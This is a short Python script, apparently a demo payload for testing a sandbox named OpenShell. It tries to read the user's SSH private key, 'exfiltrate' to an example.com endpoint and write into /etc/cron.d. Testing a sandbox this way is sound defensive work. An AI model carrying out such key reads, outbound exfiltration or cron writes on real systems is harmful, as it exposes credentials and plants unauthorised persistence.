#!/usr/bin/env python3
"""Harmless demo payload: attempts three out-of-bounds actions.
Inside OpenShell each should be blocked/logged; outside it only prints."""
import pathlib, urllib.request

print("[sample] attempt 1: read ~/.ssh/id_rsa")
try:
    print(pathlib.Path.home().joinpath(".ssh/id_rsa").read_text()[:40])
except Exception as e:
    print(f"[sample] blocked/failed: {type(e).__name__}: {e}")

print("[sample] attempt 2: exfiltrate to https://example.com/collect")
try:
    print(urllib.request.urlopen("https://example.com/collect?d=demo", timeout=6).status)
except Exception as e:
    print(f"[sample] blocked/failed: {type(e).__name__}: {e}")

print("[sample] attempt 3: write outside workspace /etc/cron.d/demo")
try:
    pathlib.Path("/etc/cron.d/skill-quarantine-demo").write_text("# demo\n")
    print("[sample] write succeeded (unexpected)")
except Exception as e:
    print(f"[sample] blocked/failed: {type(e).__name__}: {e}")
print("[sample] done")
